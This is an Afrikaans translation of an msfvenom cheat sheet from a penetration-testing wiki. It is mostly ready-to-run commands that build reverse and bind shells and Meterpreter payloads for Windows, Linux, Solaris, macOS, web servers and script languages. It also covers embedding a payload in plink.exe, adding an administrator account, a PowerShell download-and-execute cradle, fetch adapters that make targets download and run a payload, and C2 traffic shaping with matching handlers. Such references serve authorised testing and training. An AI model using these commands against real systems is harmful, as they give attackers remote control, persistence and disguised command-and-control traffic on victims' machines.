# <span class="translation-source-anchor" id="msfvenom---cheatsheet"></span>MSFVenom - Spiekbrief

{{#include ../../banners/hacktricks-training.md}}

---

## <span class="translation-source-anchor" id="basic-msfvenom"></span>Basiese msfvenom

`msfvenom -p <PAYLOAD> -e <ENCODER> -f <FORMAT> -i <ENCODE COUNT> LHOST=<IP>`

Gebruik `-a` om die loonvragargitektuur te kies en `--platform` om die teikenplatform te kies.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="listing"></span>Lys

```bash
msfvenom -l payloads #Payloads
msfvenom -l encoders #Encoders
```

Hierdie opdragte lys die loonvrag- en enkodeerdermodules wat in die geïnstalleerde raamwerk beskikbaar is.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="common-params-when-creating-a-shellcode"></span>Algemene parameters wanneer ’n shellcode geskep word

```bash
-b "\x00\x0a\x0d"
-f c
-e x86/shikata_ga_nai -i 5
EXITFUNC=thread
PrependSetuid=True #Use this to create a shellcode that will execute something with SUID
```

Die vlae wat hier getoon word, kies ongeldige karakters, uitvoerformaat, enkodeerder en enkoderingsiterasies.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="https-meterpreter-traffic-shaping"></span>Vorming van HTTP(S)-Meterpreter-verkeer

Metasploit 6.5 het die `MALLEABLEC2`-opsie bygevoeg vir gefaseerde en ongesfasede omgekeerde HTTP(S)-Meterpreter-loonvragte. Die profiel kan URI’s, gebruikersagente, versoek-/antwoordopskrifte, die plasing van verbindings-ID’s en ondersteunde liggaamenkoderings/-omhulsels verander. Sowel die gegenereerde loonvrag as die hanteerder daarvan moet **dieselfde plaaslike profiel** laai. ’n Gefaseerde loonvrag se aanvanklike versoek om die Meterpreter-fase is nie gevorm nie; verkies dus ’n ongesfasede loonvrag soos `windows/x64/meterpreter_reverse_https` wanneer die eerste versoek ook by die profiel moet pas.<sup>[[3]](#references)</sup>

```bash
msfvenom -p windows/x64/meterpreter_reverse_https \
  LHOST=10.10.10.10 LPORT=443 MALLEABLEC2=/opt/profiles/web.profile \
  -f exe -o reverse_https.exe
```

Stel die ooreenstemmende hanteerder op met dieselfde loonvrag en profiel:<sup>[[3]](#references)</sup>

```text
use exploit/multi/handler
set payload windows/x64/meterpreter_reverse_https
set LHOST 10.10.10.10
set LPORT 443
set MALLEABLEC2 /opt/profiles/web.profile
run
```

Slegs die direktiewe wat as geïmplementeer gedokumenteer is, beïnvloed verkeer; nieondersteunde profielblokke kan suksesvol ontleed word sonder enige uitwerking.<sup>[[3]](#references)</sup>

## **Windows**

### <span class="translation-source-anchor" id="reverse-shell"></span>**Omgekeerde dop**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f exe > reverse.exe
```

### <span class="translation-source-anchor" id="bind-shell"></span>Bind-dop

```bash
msfvenom -p windows/meterpreter/bind_tcp RHOST=(IP Address) LPORT=(Your Port) -f exe > bind.exe
```

### <span class="translation-source-anchor" id="create-user"></span>Skep gebruiker

```bash
msfvenom -p windows/adduser USER=attacker PASS=attacker@123 -f exe > adduser.exe
```

### <span class="translation-source-anchor" id="cmd-shell"></span>CMD-dop

```bash
msfvenom -p windows/shell/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f exe > prompt.exe
```

### <span class="translation-source-anchor" id="execute-command"></span>**Voer opdrag uit**

```bash
msfvenom -a x86 --platform Windows -p windows/exec CMD="powershell \"IEX(New-Object Net.webClient).downloadString('http://IP/nishang.ps1')\"" -f exe > pay.exe
msfvenom -a x86 --platform Windows -p windows/exec CMD="net localgroup administrators shaun /add" -f exe > pay.exe
```

### <span class="translation-source-anchor" id="encoder"></span>Enkodeerder

```bash
msfvenom -p windows/meterpreter/reverse_tcp -e shikata_ga_nai -i 3 -f exe > encoded.exe
```

> **Enkodering is nie AV-ontduiking nie:** enkodeerders soos `x86/shikata_ga_nai` is hoofsaaklik nuttig om beperkings op ongeldige karakters te hanteer. Herhaalde enkodering is nie ’n betroubare AV-ontduikingstegniek nie.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="embedded-inside-executable"></span>Ingebed in uitvoerbare lêer

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=<IP> LPORT=<PORT> -x /usr/share/windows-binaries/plink.exe -f exe -o plinkmeter.exe
```

## <span class="translation-source-anchor" id="linux-payloads"></span>Linux-loonvragte

### <span class="translation-source-anchor" id="reverse-shell-1"></span>Omgekeerde dop

```bash
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f elf > reverse.elf
msfvenom -p linux/x64/shell_reverse_tcp LHOST=IP LPORT=PORT -f elf > shell.elf
```

### <span class="translation-source-anchor" id="bind-shell-1"></span>Binddop

```bash
msfvenom -p linux/x86/meterpreter/bind_tcp RHOST=(IP Address) LPORT=(Your Port) -f elf > bind.elf
```

### SunOS (Solaris)

```bash
msfvenom --platform=solaris --payload=solaris/x86/shell_reverse_tcp LHOST=(ATTACKER IP) LPORT=(ATTACKER PORT) -f elf -e x86/shikata_ga_nai -b '\x00' > solshell.elf
```

## <span class="translation-source-anchor" id="mac-payloads"></span>**MAC-loonvragte**

### <span class="translation-source-anchor" id="reverse-shell-2"></span>**Omgekeerde dop:**

```bash
msfvenom -p osx/x86/shell_reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f macho > reverse.macho
```

### <span class="translation-source-anchor" id="bind-shell-2"></span>**Binddop**

```bash
msfvenom -p osx/x86/shell_bind_tcp RHOST=(IP Address) LPORT=(Your Port) -f macho > bind.macho
```

## <span class="translation-source-anchor" id="web-based-payloads"></span>**Webgebaseerde loonvragte**

### **PHP**

#### <span class="translation-source-anchor" id="reverse-shell-3"></span>Omgekeerde dop**l**

```bash
msfvenom -p php/meterpreter_reverse_tcp LHOST=<IP> LPORT=<PORT> -f raw > shell.php
cat shell.php | pbcopy && echo '<?php ' | tr -d '\n' > shell.php && pbpaste >> shell.php
```

### ASP/x

#### <span class="translation-source-anchor" id="reverse-shell-4"></span>Omgekeerde dop

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f asp >reverse.asp
msfvenom -p windows/meterpreter/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f aspx >reverse.aspx
```

### JSP

#### <span class="translation-source-anchor" id="reverse-shell-5"></span>Omgekeerde dop

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f raw> reverse.jsp
```

### WAR

#### <span class="translation-source-anchor" id="reverse-shell-6"></span>Omgekeerde dop

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f war > reverse.war
```

### NodeJS

```bash
msfvenom -p nodejs/shell_reverse_tcp LHOST=(IP Address) LPORT=(Your Port)
```

## <span class="translation-source-anchor" id="script-language-payloads"></span>**Skriptaal-loonvragte**

### **Perl**

```bash
msfvenom -p cmd/unix/reverse_perl LHOST=(IP Address) LPORT=(Your Port) -f raw > reverse.pl
```

### **Python**

```bash
msfvenom -p cmd/unix/reverse_python LHOST=(IP Address) LPORT=(Your Port) -f raw > reverse.py
```

### **Bash**

```bash
msfvenom -p cmd/unix/reverse_bash LHOST=<Local IP Address> LPORT=<Local Port> -f raw > shell.sh
```

## <span class="translation-source-anchor" id="fetch-payload-adapters"></span>Haal loonvragadapters op

Haal loonvragte op en lewer ’n opdrag wat ’n beskikbare nutsprogram op die teiken laat aflaai en ’n onderliggende inheemse loonvrag laat uitvoer. Hulle name volg `cmd/<platform>/<fetch-protocol>/<served-payload>`; HTTP(S)-, SMB- en TFTP-adapters is beskikbaar, met aflaaiprogramkeuses wat van die teikenplatform afhang.<sup>[[2]](#references)</sup>

Genereer byvoorbeeld ’n Linux-`wget`-opdrag wat ’n x64 Meterpreter-loonvrag vanaf poort 8080 aflaai en dit op poort 4444 terugkoppel:<sup>[[2]](#references)</sup>

```bash
msfvenom -p cmd/linux/http/x64/meterpreter/reverse_tcp \
  FETCH_COMMAND=WGET FETCH_SRVHOST=10.10.10.10 FETCH_SRVPORT=8080 \
  LHOST=10.10.10.10 LPORT=4444 -f raw
```

Begin die **haalhanteerder** met dieselfde instellings; dit huisves die gegenereerde ELF en begin ook die hanteerder vir die bediende Meterpreter-loonvrag:<sup>[[2]](#references)</sup>

```text
use payload/cmd/linux/http/x64/meterpreter/reverse_tcp
set FETCH_COMMAND WGET
set FETCH_SRVHOST 10.10.10.10
set FETCH_SRVPORT 8080
set LHOST 10.10.10.10
set LPORT 4444
to_handler
```

Nuttige afhanklike opsies sluit `FETCH_PIPE=true` in om, waar dit ondersteun word, ’n korter HTTP(S)-opdrag uit te stuur, asook `FETCH_FILELESS=shell`, `shell-search` of `python3.8+` om ’n Linux-ELF vanaf ’n anonieme lêerbeskrywer uit te voer. Lêerlose modusse vereis Linux-kernweergawe 3.17 of later; ondersoek die presiese adapter met `msfvenom -p <FETCH_PAYLOAD> --list-options`, aangesien ondersteunde kombinasies verskil.<sup>[[2]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Hoe om msfvenom te gebruik](https://github.com/rapid7/metasploit-framework/wiki/How-to-use-msfvenom/eb69bce6cf0d2ba0e876c57b87793bf31c915bb7)
- [2] [Hoe om Fetch Payloads te gebruik](https://docs.metasploit.com/docs/development/developing-modules/guides/how-to-use-fetch-payloads.html)
- [3] [Veranderbare C2-profiele](https://docs.metasploit.com/docs/using-metasploit/advanced/meterpreter/meterpreter-malleable-c2-profiles.html)
{{#include ../../banners/hacktricks-training.md}}
